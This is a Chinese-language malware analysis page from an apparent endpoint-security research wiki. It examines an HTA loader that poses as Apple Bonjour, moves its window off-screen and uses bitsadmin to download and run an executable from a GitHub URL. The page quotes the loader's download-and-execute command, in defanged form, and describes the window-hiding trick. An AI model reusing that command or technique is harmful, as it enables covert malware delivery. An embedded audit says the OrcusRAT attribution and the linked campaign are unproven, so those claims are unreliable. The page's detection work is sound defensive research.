---
type: sample-analysis
title: "Windows 2026-03 OrcusRAT（首次入库远控家族）伪装 Bonjour 的 869 字节离屏隐身 HTA（Window.MoveTo -4000,-4000 + bitsadmin 直拉 GitHub 载荷实样）"
track: 其他用户行为诱骗
platform: Windows
family: "OrcusRAT-Bitsadmin-HTA"
sha256: b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc
sample_date: "2026-03-23"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b4580444411800ce/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.hta"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-HTA-MSHTA", "Windows-LOLBin-Bitsadmin"]
coercion_mechanisms: ["forged-bonjour-application-lure"]
evasion_techniques: ["offscreen-window-moveto-minus4000", "hidden-window-bitsadmin", "github-raw-payload-hosting"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Windows 2026-03 OrcusRAT（首次入库远控家族）伪装 Bonjour 的 869 字节离屏隐身 HTA（Window.MoveTo -4000,-4000 + bitsadmin 直拉 GitHub 载荷实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`OrcusRAT-Bitsadmin-HTA` | 关联事件页：[[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc` |
| **归档 SHA-256（MalwareBazaar）** | `b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc` |
| **原始样本名 / 格式 / 体积** | `1093d8a22a7de0ebe6c792af8402689b.hta` / `hta` / `869` bytes |
| **捕获时间 / 家族标签** | `2026-03-23` / `OrcusRAT` |
| **本地解压样本路径（永久留存）** | [b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.hta](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b4580444411800ce/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.hta) |
| **本地原始加密归档（永久留存）** | [b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-03-23 捕获的 **全库首例商业远控 `OrcusRAT` 极简 869 字节武器化 HTA 实样**。样本将应用名称伪造为苹果局域网服务 `<hta:application applicationname="Bonjour">`，启动瞬间执行 `Window.ReSizeTo 0, 0` 与 **`Window.MoveTo -4000, -4000`** 将窗口瞬间挪出可见桌面坐标之外，随即借 Windows 原生后台传输工具 **`bitsadmin /transfer 8 hxxps://github[.]com/om1cr0n-team/Lizardium/raw/refs/heads/main/tr[.]exe`** 依托合法 GitHub 域名拉取落地并静默启动 `OrcusRAT`！

### 实测字节级取证证据
- 离屏隐身 + `bitsadmin` 拉取 GitHub 完整铁证：`Window.ReSizeTo 0, 0; Window.MoveTo -4000, -4000`、`oShell.Run 'bitsadmin /transfer 8 hxxps://github[.]com/om1cr0n-team/Lizardium/raw/refs/heads/main/tr[.]exe ' & Str, DontShowWindow, WaitUntilFinished`。

## 3. 端到端诱骗与执行链条

经钓鱼附件或 URL 调用 `mshta.exe` 打开 869 字节 HTA -> 零尺寸移出屏幕 `-4000,-4000` 隐身 -> 借 `bitsadmin` 从 GitHub 下载 `tr.exe` 并自动执行植入 `OrcusRAT`。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.hta` 含 `Window.MoveTo -` 负坐标隐身 + `bitsadmin /transfer` 下载 `.exe` 100% 静态判黑；`HSDR` 阻断 `mshta.exe` 派生 `bitsadmin.exe` 拉取可执行体并运行。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 869 字节明文 VBScript/HTA，离屏窗口、bitsadmin 下载与 %Temp% 执行链完整可静态判定，SG 可解。
- **落盘二进制精确校验**：`SHA-256 = b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b4580444411800ce/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.hta)

**实证复核摘要**：实样为 869 字节明文 HTA/VBScript 下载器：先将窗口尺寸归零并移至 (-4000,-4000) 实现离屏隐身，再用 bitsadmin 从 GitHub 原始地址拉取 tr[.]exe 至 %Temp% 目录并执行。本地证据仅覆盖加载器层，最终载荷与 OrcusRAT 家族归属均未实测；因样本无任何权限诱导界面、以静默投递为核心，应改列 RAT/静默投递子轨。

**本地磁盘实测证据锚点**：
- 全文 869 字节明文 VBScript：Window[.]ReSizeTo 0,0 与 Window[.]MoveTo -4000,-4000 将 HTA 窗口归零尺寸并移出屏幕；
- bitsadmin /transfer 8 从 hxxps://github[.]com/om1cr0n-team/Lizardium/raw/refs/heads/main/tr[.]exe 下载至 %Temp%\tr[.]exe，下载进程以窗口样式 0（隐藏）运行，随后直接执行该文件；
- hta:application applicationname="Bonjour" width="10px" height="10px"，证实其伪装 Apple Bonjour 应用。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 将家族定为 OrcusRAT 并称“全库首例商业远控”，但 ground_truth 仅含 869 字节 HTA 文本，未包含 tr[.]exe 载荷或任何 OrcusRAT 字符串，该归属无法证实；
- parent_page 指向“MuddyWater 劫持邮箱诱装 Atera-SimpleHelp”事件，但本地证据的下载源为 github[.]com/om1cr0n-team/Lizardium，二者无实证关联；
- 样本窗口被移至屏幕外且无任何权限/密码诱导界面，归入“高危权限诱导”缺乏行为支撑，应改列静默投递子轨。
<!-- CLAUDE_AUDIT_END -->
